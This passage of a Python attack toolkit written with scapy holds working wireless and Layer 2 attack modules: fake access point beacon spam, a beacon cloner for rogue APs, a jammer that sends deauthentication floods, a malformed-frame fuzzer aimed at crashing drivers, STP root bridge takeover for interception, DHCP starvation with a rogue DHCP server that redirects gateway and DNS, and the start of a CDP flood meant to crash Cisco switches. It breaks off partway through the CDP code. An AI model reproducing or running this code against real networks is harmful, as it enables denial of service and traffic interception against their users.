        "Martin Router King", "John Wilkes Bluetooth",
        "Loading...", "Error 404: WiFi Not Found",
        "I'm Watching You", "Please Connect For Free Money",
        "Searching...", "This Is Not Free Internet",
        "Bill Wi the Science Fi", "Winternet Is Coming",
        "The LAN Before Time", "Router? I Hardly Know Her",
        "GetOffMyLawn", "MOM_CLICK_HERE_FOR_INTERNET",
        "SkyNet_Global_Consciousness", "Hack The Planet",
    ]

    ssids = []
    if src == "1":
        count = safe_int("  How many fake APs [default=50]: ", default=50)
        ssids = ["".join(random.choices(
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
            k=random.randint(4, 20))) for _ in range(count)]
    elif src == "2":
        ssids = TROLL_SSIDS
    elif src == "3":
        raw = safe_input("  Enter SSIDs (comma-separated): ").strip()
        ssids = [s.strip() for s in raw.split(",") if s.strip()]
    elif src == "4":
        wl = safe_input(f"  Wordlist path [{DEFAULT_WORDLIST}]: ").strip() or DEFAULT_WORDLIST
        try:
            with open(wl, "r", errors="replace") as f:
                all_words = [l.strip() for l in f if 1 <= len(l.strip()) <= 32]
            count = safe_int(f"  How many SSIDs from wordlist [default=50]: ", default=50)
            ssids = random.sample(all_words, min(count, len(all_words)))
        except Exception as e:
            print(f"  [!] Cannot read wordlist: {e}")
            press_enter(); return

    if not ssids:
        print("  [!] No SSIDs loaded."); press_enter(); return

    enc_ch = safe_input("  Encryption shown [1=WPA2, 2=WPA, 3=OPEN, default=1]: ").strip() or "1"
    enc    = {"1": "WPA2", "2": "WPA", "3": "OPEN"}.get(enc_ch, "WPA2")
    chan   = safe_int("  Channel [1-13, 0=random per AP, default=0]: ", default=0)
    rate_hz = safe_int("  Beacons per second per AP [default=10]: ", default=10)

    if safe_input(f"\n  Launch {len(ssids)} fake APs? [y/N]: ").strip().lower() != "y":
        return

    stop_spam = threading.Event()
    sent_total = [0]
    sent_lock  = threading.Lock()

    def spam_one(ssid, bssid, ch):
        interval = 1.0 / max(rate_hz, 1)
        pkt = _make_beacon(ssid, bssid, ch, enc)
        while not stop_spam.is_set():
            try:
                sendp(pkt, iface=iface, verbose=False)
                with sent_lock:
                    sent_total[0] += 1
            except Exception:
                pass
            time.sleep(interval + random.uniform(-0.01, 0.01))

    threads = []
    for ssid in ssids:
        bssid = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))
        ch    = chan if chan > 0 else random.randint(1, 13)
        t = threading.Thread(target=spam_one, args=(ssid, bssid, ch), daemon=True)
        t.start()
        threads.append(t)

    print(f"\n  [✓] {len(threads)} fake APs running. Ctrl+C to stop.\n")
    try:
        while not stop_spam.is_set():
            with sent_lock:
                s = sent_total[0]
            print(f"\r  Beacons sent: {s:>8}  |  APs: {len(threads)}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        stop_spam.set()
    print(f"\n\n  [✓] Stopped. Total beacons sent: {sent_total[0]}")
    press_enter()


# ── [24] BEACON CLONER ────────────────────────────────────────────────────────
# Captures a live beacon from the target AP, stores all IE bytes exactly as-is,
# then replays that exact byte sequence from our MAC.
# The clone is byte-for-byte identical to the original — same RSN IE, same
# vendor IEs, same HT capabilities, same everything.
# Use cases: rogue AP that passes automated similarity checks, passive AP testing.

def beacon_cloner(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   BEACON CLONER — BYTE-FOR-BYTE AP REPLICA                   ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  Target  : {ssid}  ({bssid})")
    print(f"  Channel : {channel}\n")
    print(f"  Capturing live beacon to extract exact IE sequence...")

    set_channel(iface, channel)
    time.sleep(0.3)

    captured = [None]
    cap_done = threading.Event()
    cap_stop = threading.Event()

    def grab(pkt):
        if not pkt.haslayer(Dot11Beacon):
            return
        if (pkt[Dot11].addr3 or "").lower() != bssid.lower():
            return
        captured[0] = pkt
        cap_done.set()

    threading.Thread(
        target=lambda: sniff(iface=iface, prn=grab, store=False,
                             stop_filter=lambda _: cap_stop.is_set()),
        daemon=True
    ).start()

    cap_done.wait(timeout=15)
    cap_stop.set()
    time.sleep(0.2)

    if captured[0] is None:
        print(f"  [!] No beacon received from {bssid}. Check channel.")
        press_enter(); return

    real_pkt = captured[0]
    print(f"  [✓] Beacon captured — {len(bytes(real_pkt))} bytes\n")

    # Show what IEs were captured
    ies = {}
    try:
        elt = real_pkt[Dot11Elt]
        ie_names = {0:"SSID",1:"Rates",3:"Channel",5:"TIM",45:"HT-Cap",
                    48:"RSN/WPA2",50:"Ext-Rates",61:"HT-Op",127:"Ext-Cap",221:"Vendor"}
        while isinstance(elt, Dot11Elt):
            ies[elt.ID] = bytes(elt.info)
            elt = elt.payload
    except Exception:
        pass
    print(f"  IEs captured: {', '.join(str(k) for k in sorted(ies.keys()))}\n")

    # Our spoofed BSSID
    our_mac = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))
    print(f"  Our clone MAC: {our_mac}")
    use_own = safe_input("  Use own MAC instead of random? [y/N]: ").strip().lower()
    if use_own == "y":
        our_mac = read_mac(iface) or our_mac

    rate_hz = safe_int("  Beacons per second [default=10]: ", default=10)

    if safe_input("\n  Start cloning? [y/N]: ").strip().lower() != "y":
        return

    # Rebuild beacon with our MAC but original IE payload
    def build_clone():
        dot11   = Dot11(type=0, subtype=8,
                        addr1="ff:ff:ff:ff:ff:ff",
                        addr2=our_mac, addr3=our_mac)
        # Re-use the exact Dot11Beacon + all IE layers from captured packet
        beacon_layer = real_pkt[Dot11Beacon]
        return RadioTap() / dot11 / beacon_layer

    clone_pkt = build_clone()
    stop_clone = threading.Event()
    sent = [0]

    print(f"\n  [✓] Cloning beacon for {ssid}. Ctrl+C to stop.\n")
    interval = 1.0 / max(rate_hz, 1)
    try:
        while not stop_clone.is_set():
            sendp(clone_pkt, iface=iface, verbose=False)
            sent[0] += 1
            print(f"\r  Cloned beacons: {sent[0]:>8}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass
    finally:
        stop_clone.set()
    print(f"\n\n  [✓] Clone stopped. Sent {sent[0]} beacons.")
    press_enter()


# ── [25] BEACON JAMMER ────────────────────────────────────────────────────────
# Makes a target AP vanish from all nearby wifi scanners.
# Method: lock to target channel, listen for the AP's beacon,
# immediately send a flood of our own beacons on the same BSSID but with
# a deliberately invalid/zero SSID IE and 0 capability — this overwrites
# the AP's entry in nearby clients' scan tables.
# Also sends deauth floods to disrupt any connected clients.
# The real AP still exists but clients can no longer see it.

def beacon_jammer(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   BEACON JAMMER — AP SUPPRESSION / DISAPPEAR                 ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  Target  : {ssid}  ({bssid})")
    print(f"  Channel : {channel}\n")
    print(f"  Method  : Overwrite scan table entry + deauth flood\n")
    print(f"  WARNING : This will disconnect all clients from {ssid}")
    print(f"            and make it invisible to nearby devices.\n")

    if safe_input("  Continue? [y/N]: ").strip().lower() != "y":
        return

    set_channel(iface, channel)
    time.sleep(0.3)

    stop_jam = threading.Event()
    stats = {"poison": 0, "deauth": 0}
    stats_lock = threading.Lock()

    # Build poison beacon: same BSSID but empty SSID + zero capability
    # This corrupts the scan table entry for this BSSID on nearby devices
    poison_pkt = (RadioTap() /
                  Dot11(type=0, subtype=8,
                        addr1="ff:ff:ff:ff:ff:ff",
                        addr2=bssid, addr3=bssid) /
                  Dot11Beacon(cap=0x0000) /
                  Dot11Elt(ID=0, info=b"") /        # empty SSID
                  Dot11Elt(ID=1, info=b'\x82\x84') /
                  Dot11Elt(ID=3, info=bytes([channel])))

    # Deauth: broadcast + spray known clients
    deauth_bcast = (RadioTap() /
                    Dot11(type=0, subtype=12,
                          addr1="ff:ff:ff:ff:ff:ff",
                          addr2=bssid, addr3=bssid) /
                    Dot11Deauth(reason=7))

    def poison_loop():
        while not stop_jam.is_set():
            try:
                # Burst of 5 poison beacons right after the real one would fire
                for _ in range(5):
                    sendp(poison_pkt, iface=iface, verbose=False)
                    with stats_lock:
                        stats["poison"] += 1
                time.sleep(0.08)   # ~12x per second — faster than 10Hz real beacons
            except Exception:
                time.sleep(0.1)

    def deauth_loop():
        known = list(clients.get(bssid, []))
        while not stop_jam.is_set():
            try:
                sendp(deauth_bcast, iface=iface, verbose=False, count=3)
                with stats_lock:
                    stats["deauth"] += 3
                for c in known:
                    if stop_jam.is_set():
                        break
                    pkt = (RadioTap() /
                           Dot11(type=0, subtype=12,
                                 addr1=c, addr2=bssid, addr3=bssid) /
                           Dot11Deauth(reason=7))
                    sendp(pkt, iface=iface, verbose=False, count=2)
                    with stats_lock:
                        stats["deauth"] += 2
                time.sleep(0.5)
            except Exception:
                time.sleep(0.1)

    threading.Thread(target=poison_loop, daemon=True).start()
    threading.Thread(target=deauth_loop, daemon=True).start()

    print(f"  [✓] Jamming {ssid} — Ctrl+C to stop\n")
    try:
        while not stop_jam.is_set():
            with stats_lock:
                p, d = stats["poison"], stats["deauth"]
            print(f"\r  Poison beacons: {p:>8}  Deauths: {d:>8}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        stop_jam.set()
    print(f"\n\n  [✓] Jam stopped.")
    press_enter()


# ── [26] BEACON FUZZER ────────────────────────────────────────────────────────
# Sends intentionally malformed 802.11 beacon frames to probe for driver bugs.
# Each fuzz case targets a specific field or IE for boundary/type confusion.
# Fuzz modes:
#   • IE overflow    : IE with length > actual data (buffer over-read)
#   • IE length=0    : zero-length IEs for every known tag
#   • Crazy SSID     : SSID IE with length 255, all null / all 0xFF / random
#   • Negative rates : Supported Rates IE with invalid rate values
#   • RSN overflow   : RSN IE with pairwise count = 0xFFFF
#   • Duplicate IEs  : send same IE ID 50 times in a row
#   • Huge cap field : Dot11Beacon cap = 0xFFFF
#   • Random garbage : fully random IE stream

_FUZZ_CASES = [
    ("IE length overflow",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:01",
                       addr3="02:de:ad:be:ef:01") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, len=255, info=b"FUZZ" * 10))),  # len > info

    ("Zero-length SSID IE",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:02",
                       addr3="02:de:ad:be:ef:02") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, info=b""))),

    ("255-byte SSID all-null",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:03",
                       addr3="02:de:ad:be:ef:03") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, info=b"\x00" * 255))),

    ("255-byte SSID all-0xFF",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:04",
                       addr3="02:de:ad:be:ef:04") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, info=b"\xff" * 255))),

    ("Invalid supported rates",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:05",
                       addr3="02:de:ad:be:ef:05") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, info=b"FUZZ") /
                 Dot11Elt(ID=1, info=bytes(range(0, 255, 8))))),  # 32 invalid rates

    ("RSN IE pairwise count overflow",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:06",
                       addr3="02:de:ad:be:ef:06") /
                 Dot11Beacon(cap=0x0431) /
                 Dot11Elt(ID=0, info=b"FUZZ") /
                 Dot11Elt(ID=48, info=b'\x01\x00'           # version=1
                                      b'\x00\x0f\xac\x04'  # group CCMP
                                      b'\xff\xff'           # pairwise count = 65535
                                      b'\x00' * 50))),      # garbage data

    ("Duplicate IE ID flood",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:07",
                       addr3="02:de:ad:be:ef:07") /
                 Dot11Beacon(cap=0x0431) /
                 # 30 copies of SSID IE
                 b''.join([bytes(Dot11Elt(ID=0, info=b"FUZZ")) for _ in range(30)]))),

    ("Max capability bits",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:08",
                       addr3="02:de:ad:be:ef:08") /
                 Dot11Beacon(cap=0xFFFF) /
                 Dot11Elt(ID=0, info=b"FUZZ"))),

    ("Random IE garbage stream",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5)),
                       addr3="02:de:ad:be:ef:09") /
                 Dot11Beacon(cap=random.randint(0, 0xFFFF)) /
                 bytes([random.randint(0, 255) for _ in range(random.randint(20, 200))]))),

    ("Zero-length every standard IE",
     lambda ch: (RadioTap() /
                 Dot11(type=0, subtype=8,
                       addr1="ff:ff:ff:ff:ff:ff",
                       addr2="02:de:ad:be:ef:0a",
                       addr3="02:de:ad:be:ef:0a") /
                 Dot11Beacon(cap=0x0431) /
                 b''.join([bytes(Dot11Elt(ID=i, info=b""))
                           for i in [0, 1, 3, 5, 45, 48, 50, 61, 127, 221]]))),
]


def beacon_fuzzer(iface, target=None):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   BEACON FUZZER — DRIVER CRASH / VULNERABILITY TESTER        ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    if target:
        print(f"  Target vicinity: {target['ssid']}  CH{target['channel']}")
        set_channel(iface, target["channel"])
    else:
        ch = safe_int("  Channel to fuzz on [default=1]: ", default=1)
        set_channel(iface, ch)
    time.sleep(0.2)

    print(f"\n  Fuzz cases available:\n")
    for i, (name, _) in enumerate(_FUZZ_CASES):
        print(f"    [{i}] {name}")

    print(f"\n  [A] All cases in sequence")
    print(f"  [R] Repeat single case rapidly\n")

    ch = target["channel"] if target else 1
    mode = safe_input("  Mode [A/R/case number, default=A]: ").strip().upper() or "A"

    repeats = safe_int("  Repeat each case N times [default=100]: ", default=100)
    rate    = safe_int("  Frames per second [default=20]: ", default=20)
    interval = 1.0 / max(rate, 1)

    stop_fuzz = threading.Event()
    sent_total = [0]

    if safe_input("\n  Start fuzzing? [y/N]: ").strip().lower() != "y":
        return

    print(f"\n  [✓] Fuzzing — Ctrl+C to stop\n")

    try:
        if mode == "A":
            cases = _FUZZ_CASES
        elif mode == "R":
            idx = safe_int("  Case index: ", default=0)
            idx = max(0, min(idx, len(_FUZZ_CASES) - 1))
            cases = [_FUZZ_CASES[idx]] * 999_999
        else:
            try:
                idx = int(mode)
                cases = [_FUZZ_CASES[idx % len(_FUZZ_CASES)]]
            except ValueError:
                cases = _FUZZ_CASES

        for name, builder in cases:
            if stop_fuzz.is_set():
                break
            print(f"\r  [{sent_total[0]:>8}]  Fuzzing: {name[:55]:<55}", end="", flush=True)
            try:
                pkt = builder(ch)
            except Exception:
                continue
            for _ in range(repeats):
                if stop_fuzz.is_set():
                    break
                try:
                    sendp(pkt, iface=iface, verbose=False)
                    sent_total[0] += 1
                except Exception:
                    pass
                time.sleep(interval)

    except KeyboardInterrupt:
        pass
    finally:
        stop_fuzz.set()

    print(f"\n\n  [✓] Fuzzing complete. Total frames: {sent_total[0]}")
    press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  YERSINIA — LAYER 2 ATTACK FRAMEWORK
#  Python reimplementation of Yersinia's core attack modules.
#  Operates on the wired/LAN interface (not the WiFi monitor interface).
#
#  [27] STP Root Attack    — become root bridge, intercept all LAN traffic
#  [28] DHCP Starvation    — exhaust DHCP pool, deny IPs to legitimate clients
#  [29] CDP Flood          — crash Cisco switches with fake CDP announcements
#  [30] VLAN Hopping       — double-tagged 802.1Q frames to escape VLAN boundary
# ══════════════════════════════════════════════════════════════════════════════

try:
    from scapy.all import (
        Ether, IP, UDP, BOOTP, DHCP, LLC, STP,
        Dot3, Raw
    )
    HAS_L2 = True
except ImportError:
    HAS_L2 = False


def _yersinia_header(title):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   YERSINIA — {title:<48}║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")


def _get_lan_iface():
    """Pick the wired (non-monitor, non-loopback) interface for L2 attacks."""
    r = run("ip -o link show | awk -F': ' '{print $2}'")
    ifaces = [l.strip() for l in r.stdout.splitlines()
              if l.strip() and l.strip() not in ("lo",)
              and "mon" not in l and "wl" not in l]
    return ifaces[0] if ifaces else None


def _lan_iface_prompt():
    iface = _get_lan_iface()
    r = run("ip -o link show | awk -F': ' '{print $2}'")
    all_ifaces = [l.strip() for l in r.stdout.splitlines() if l.strip() and l.strip() != "lo"]
    print(f"  Available interfaces: {', '.join(all_ifaces)}")
    chosen = safe_input(f"  LAN interface [{iface or 'eth0'}]: ").strip() or iface or "eth0"
    return chosen


# ── [27] STP ROOT ATTACK ──────────────────────────────────────────────────────
# IEEE 802.1D Spanning Tree Protocol root bridge election attack.
#
# Normal STP: switches elect a root bridge by comparing Bridge IDs.
# The bridge with the LOWEST bridge ID (priority + MAC) wins root.
#
# Attack: we craft BPDU Configuration frames with:
#   • Root Priority = 0 (lowest possible — guarantees we win election)
#   • Our MAC as root ID
#   • Zero path cost (direct connection to root)
#
# Effect: all switches re-converge around us as root bridge.
# All inter-VLAN traffic now flows THROUGH us → full passive intercept.
# Topology change BPDUs also flush MAC tables → brief DoS during reconvergence.

def yersinia_stp(iface=None):
    _yersinia_header("STP ROOT BRIDGE TAKEOVER")
    print(f"  Attack: forge BPDUs with priority 0 → become root bridge")
    print(f"  Effect: all switched traffic flows through us — full intercept\n")

    if not HAS_L2:
        print("  [!] scapy L2 layers not available. sudo pacman -S python-scapy")
        press_enter(); return

    lan = iface or _lan_iface_prompt()

    # Get our MAC
    our_mac_raw = run(f"cat /sys/class/net/{lan}/address").stdout.strip()
    if not our_mac_raw:
        our_mac_raw = "02:de:ad:be:ef:01"
    print(f"  Interface : {lan}")
    print(f"  Our MAC   : {our_mac_raw}\n")

    mode = safe_input("  Mode: [1] Claim root (silent)  [2] TCN flood (topology change DoS)\n  [1/2, default=1]: ").strip() or "1"
    rate = safe_int("  BPDUs per second [default=5]: ", default=5)

    if safe_input("\n  Launch STP attack? [y/N]: ").strip().lower() != "y":
        return

    stop_stp = threading.Event()
    sent = [0]

    # STP multicast destination — 01:80:C2:00:00:00
    STP_MCAST = "01:80:c2:00:00:00"

    def make_config_bpdu():
        """
        Configuration BPDU: claims we are root with priority 0.
        Bridge ID = 8 bytes: 2-byte priority + 6-byte MAC.
        Priority 0 = 0x0000 → guaranteed lowest = guaranteed root.
        """
        # Manual BPDU construction (scapy STP layer has quirks)
        # IEEE 802.3 frame → LLC SNAP → STP payload
        mac_bytes = bytes(int(x, 16) for x in our_mac_raw.split(":"))

        bpdu = (
            b'\x00\x00'          # Protocol ID = 0 (STP)
            b'\x00'              # Version = 0 (STP)
            b'\x00'              # Type = 0 (Config BPDU)
            b'\x00'              # Flags
            b'\x00\x00' + mac_bytes +  # Root ID: priority=0, MAC=ours
            b'\x00\x00\x00\x00' # Root path cost = 0
            b'\x00\x00' + mac_bytes +  # Bridge ID: priority=0, MAC=ours
            b'\x00\x01'          # Port ID
            b'\x00\x00'          # Message age
            b'\x14\x00'          # Max age = 20s
            b'\x02\x00'          # Hello time = 2s
            b'\x0f\x00'          # Forward delay = 15s
        )
        llc = b'\x42\x42\x03'   # DSAP=STP, SSAP=STP, ctrl=UI

        pkt = (Ether(dst=STP_MCAST, src=our_mac_raw, type=0x0026) /
               Raw(load=llc + bpdu))
        return pkt

    def make_tcn_bpdu():
        """Topology Change Notification BPDU — flushes all MAC tables."""
        mac_bytes = bytes(int(x, 16) for x in our_mac_raw.split(":"))
        bpdu = (
            b'\x00\x00'   # Protocol
            b'\x00'       # Version
            b'\x80'       # Type = 0x80 (TCN BPDU)
        )
        llc = b'\x42\x42\x03'
        pkt = (Ether(dst=STP_MCAST, src=our_mac_raw, type=0x0017) /
               Raw(load=llc + bpdu))
        return pkt

    cfg_pkt = make_config_bpdu()
    tcn_pkt = make_tcn_bpdu()
    interval = 1.0 / max(rate, 1)

    print(f"\n  [✓] STP attack running on {lan} — Ctrl+C to stop\n")

    try:
        while not stop_stp.is_set():
            sendp(cfg_pkt, iface=lan, verbose=False)
            sent[0] += 1
            if mode == "2":
                sendp(tcn_pkt, iface=lan, verbose=False)
                sent[0] += 1
            print(f"\r  BPDUs sent: {sent[0]:>8}  |  "
                  f"Mode: {'Root+TCN' if mode=='2' else 'Root only'}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass
    finally:
        stop_stp.set()
    print(f"\n\n  [✓] STP attack stopped. BPDUs sent: {sent[0]}")
    press_enter()


# ── [28] DHCP STARVATION ──────────────────────────────────────────────────────
# Exhausts the DHCP server's IP address pool by sending thousands of
# DHCPDISCOVER frames, each from a unique spoofed MAC address.
#
# Each DISCOVER claims a different chaddr (client hardware address).
# The DHCP server allocates and holds a lease for each one.
# Once the pool is full, legitimate clients get DHCPNAK / no response.
#
# Optional phase 2: after starvation, spin up a rogue DHCP server
# (using scapy) that hands out our IP as gateway → traffic intercept.

def yersinia_dhcp(iface=None):
    _yersinia_header("DHCP STARVATION + ROGUE SERVER")
    print(f"  Phase 1: flood DHCPDISCOVER with spoofed MACs → exhaust pool")
    print(f"  Phase 2 (optional): rogue DHCP server → redirect traffic\n")

    if not HAS_L2:
        print("  [!] scapy L2 layers not available.")
        press_enter(); return

    lan = iface or _lan_iface_prompt()
    our_mac = run(f"cat /sys/class/net/{lan}/address").stdout.strip() or "02:aa:bb:cc:dd:ee"

    rate  = safe_int("  DISCOVER packets per second [default=50]: ", default=50)
    count = safe_int("  Total packets (0=infinite) [default=1000]: ", default=1000)

    rogue = safe_input("  Enable rogue DHCP server after starvation? [y/N]: ").strip().lower() == "y"
    rogue_gw = ""
    rogue_dns = ""
    if rogue:
        our_ip = run(f"ip addr show {lan} | grep 'inet ' | awk '{{print $2}}' | cut -d/ -f1").stdout.strip()
        rogue_gw  = safe_input(f"  Rogue gateway IP [default={our_ip}]: ").strip() or our_ip
        rogue_dns = safe_input(f"  Rogue DNS IP [default={rogue_gw}]: ").strip() or rogue_gw

    if safe_input("\n  Launch DHCP starvation? [y/N]: ").strip().lower() != "y":
        return

    stop_dhcp = threading.Event()
    sent = [0]
    used_macs = set()
    interval = 1.0 / max(rate, 1)

    def random_mac():
        while True:
            octets    = [random.randint(0, 255) for _ in range(6)]
            octets[0] = (octets[0] & 0xFE) | 0x02
            mac = ":".join(f"{o:02x}" for o in octets)
            if mac not in used_macs:
                used_macs.add(mac)
                return mac, bytes(octets)

    def make_discover(mac_str, mac_bytes):
        xid = random.randint(0, 0xFFFFFFFF)
        pkt = (Ether(src=mac_str, dst="ff:ff:ff:ff:ff:ff") /
               IP(src="0.0.0.0", dst="255.255.255.255") /
               UDP(sport=68, dport=67) /
               BOOTP(chaddr=mac_bytes + b'\x00' * 10, xid=xid, flags=0x8000) /
               DHCP(options=[
                   ("message-type", "discover"),
                   ("hostname", f"host-{random.randint(1000,9999)}"),
                   ("param_req_list", [1, 3, 6, 15, 28, 51]),
                   "end"
               ]))
        return pkt

    print(f"\n  [✓] DHCP starvation running — Ctrl+C to stop\n")

    try:
        n = 0
        while not stop_dhcp.is_set():
            if count > 0 and n >= count:
                break
            mac_str, mac_bytes = random_mac()
            pkt = make_discover(mac_str, mac_bytes)
            sendp(pkt, iface=lan, verbose=False)
            sent[0] += 1
            n += 1
            print(f"\r  DISCOVER sent: {sent[0]:>8}  |  "
                  f"Unique MACs: {len(used_macs):>6}  |  "
                  f"{datetime.now().strftime('%H:%M:%S')}   ", end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        pass
    finally:
        stop_dhcp.set()

    print(f"\n\n  [✓] Starvation done. Packets: {sent[0]}  Unique MACs: {len(used_macs)}")

    if rogue and rogue_gw:
        print(f"\n  [*] Starting rogue DHCP server (gateway={rogue_gw})...")
        print(f"  [*] Ctrl+C to stop rogue server\n")

        stop_rogue = threading.Event()
        leased = {}

        def _ip_pool():
            base = ".".join(rogue_gw.split(".")[:3])
            for i in range(100, 200):
                yield f"{base}.{i}"

        ip_iter = _ip_pool()

        def rogue_handler(pkt):
            if not (pkt.haslayer(DHCP) and pkt.haslayer(BOOTP)):
                return
            msg_type = next((o[1] for o in pkt[DHCP].options
                             if isinstance(o, tuple) and o[0] == "message-type"), None)
            if msg_type not in (1, 3):   # DISCOVER or REQUEST
                return

            client_mac = pkt[Ether].src
            if client_mac not in leased:
                try:
                    leased[client_mac] = next(ip_iter)
                except StopIteration:
                    return
            offer_ip = leased[client_mac]

            resp_type = "offer" if msg_type == 1 else "ack"
            resp = (Ether(src=our_mac, dst=client_mac) /
                    IP(src=rogue_gw, dst=offer_ip) /
                    UDP(sport=67, dport=68) /
                    BOOTP(op=2, yiaddr=offer_ip,
                          siaddr=rogue_gw,
                          chaddr=pkt[BOOTP].chaddr,
                          xid=pkt[BOOTP].xid) /
                    DHCP(options=[
                        ("message-type", resp_type),
                        ("server_id",    rogue_gw),
                        ("lease_time",   86400),
                        ("subnet_mask",  "255.255.255.0"),
                        ("router",       rogue_gw),
                        ("name_server",  rogue_dns or rogue_gw),
                        "end"
                    ]))
            sendp(resp, iface=lan, verbose=False)
            print(f"\n  [★] ROGUE OFFER → {client_mac}  IP:{offer_ip}  GW:{rogue_gw}")

        try:
            sniff(iface=lan, prn=rogue_handler, store=False,
                  filter="udp and port 67",
                  stop_filter=lambda _: stop_rogue.is_set())
        except KeyboardInterrupt:
            pass
        finally:
            stop_rogue.set()

        print(f"\n  [✓] Rogue DHCP stopped. Leases issued: {len(leased)}")

    press_enter()


# ── [29] CDP FLOOD ────────────────────────────────────────────────────────────
# Cisco Discovery Protocol (CDP) is a proprietary L2 protocol run by
# Cisco switches/routers to discover neighbours.
#
# Attack: flood the switch with thousands of fake CDP announcements,
# each claiming to be a different Cisco device.
# Effect: switch's CDP neighbour table overflows → high CPU → crash or reload.
# Also poisons the network management system's topology map.
#
# CDP frame structure: Ethernet multicast → LLC SNAP → CDP TLVs

def yersinia_cdp(iface=None):
    _yersinia_header("CDP FLOOD — CISCO SWITCH TABLE OVERFLOW")
    print(f"  Attack: flood CDP neighbour table with fake Cisco devices")
    print(f"  Effect: switch CPU spike, neighbour table overflow, NMS map poison\n")

    if not HAS_L2:
        print("  [!] scapy L2 layers not available.")
        press_enter(); return

    lan = iface or _lan_iface_prompt()
    rate  = safe_int("  CDP packets per second [default=30]: ", default=30)
    count = safe_int("  Total packets (0=infinite) [default=500]: ", default=500)

    if safe_input("\n  Launch CDP flood? [y/N]: ").strip().lower() != "y":
        return

    CDP_MCAST  = "01:00:0c:cc:cc:cc"
    CDP_SNAP   = b'\xaa\xaa\x03\x00\x00\x0c\x20\x00'  # LLC SNAP for CDP
    CISCO_MODELS = [
        "Cisco IOS Software, Version 15.2(4)M3",
        "Cisco IOS Software, Version 12.4(25d)",
        "Cisco NX-OS", "Cisco IOS XE",
    ]
    CISCO_PLATFORMS = [
        "cisco WS-C3750X-48P", "cisco WS-C2960X-48FPS-L",
        "cisco CISCO2901/K9", "cisco ASR1001-X",
        "cisco C9300-48P", "cisco WS-C4507R+E",
    ]

    def _cdp_tlv(type_id: int, value: bytes) -> bytes:
        """Build a CDP TLV: type(2) + length(2, includes header) + value."""
        length = 4 + len(value)
        return struct.pack("!HH", type_id, length) + value

    def _cdp_checksum(data: bytes) -> int:
        if len(data) % 2:
            data += b'\x00'
        s = 0
        for i in range(0, len(data), 2):
            s += (data[i] << 8) | data[i+1]
        while s >> 16:
            s = (s & 0xFFFF) + (s >> 16)
        return ~s & 0xFFFF

    def make_cdp_frame(src_mac: str) -> bytes:
        device_id  = f"Switch-{random.randint(1000,9999)}"
        port_id    = f"GigabitEthernet{random.randint(0,3)}/{random.randint(0,47)}"
        ip_str     = f"192.168.{random.randint(1,254)}.{random.randint(1,254)}"
        ip_bytes   = socket.inet_aton(ip_str)
        platform   = random.choice(CISCO_PLATFORMS)
        software   = random.choice(CISCO_MODELS)
        version_id = random.randint(1, 2)

        # CDP payload: version(1) + TTL(1) + checksum(2) + TLVs
        tlvs  = _cdp_tlv(0x0001, device_id.encode())           # Device ID
        tlvs += _cdp_tlv(0x0002,                               # Addresses
                         b'\x00\x00\x00\x01'                   # addr count=1
                         b'\x01'                               # protocol type: NLPID
                         b'\x01\xcc'                           # protocol: IP (0xCC)
                         b'\x00\x04' + ip_bytes)
        tlvs += _cdp_tlv(0x0003, port_id.encode())             # Port ID
        tlvs += _cdp_tlv(0x0004,                               # Capabilities
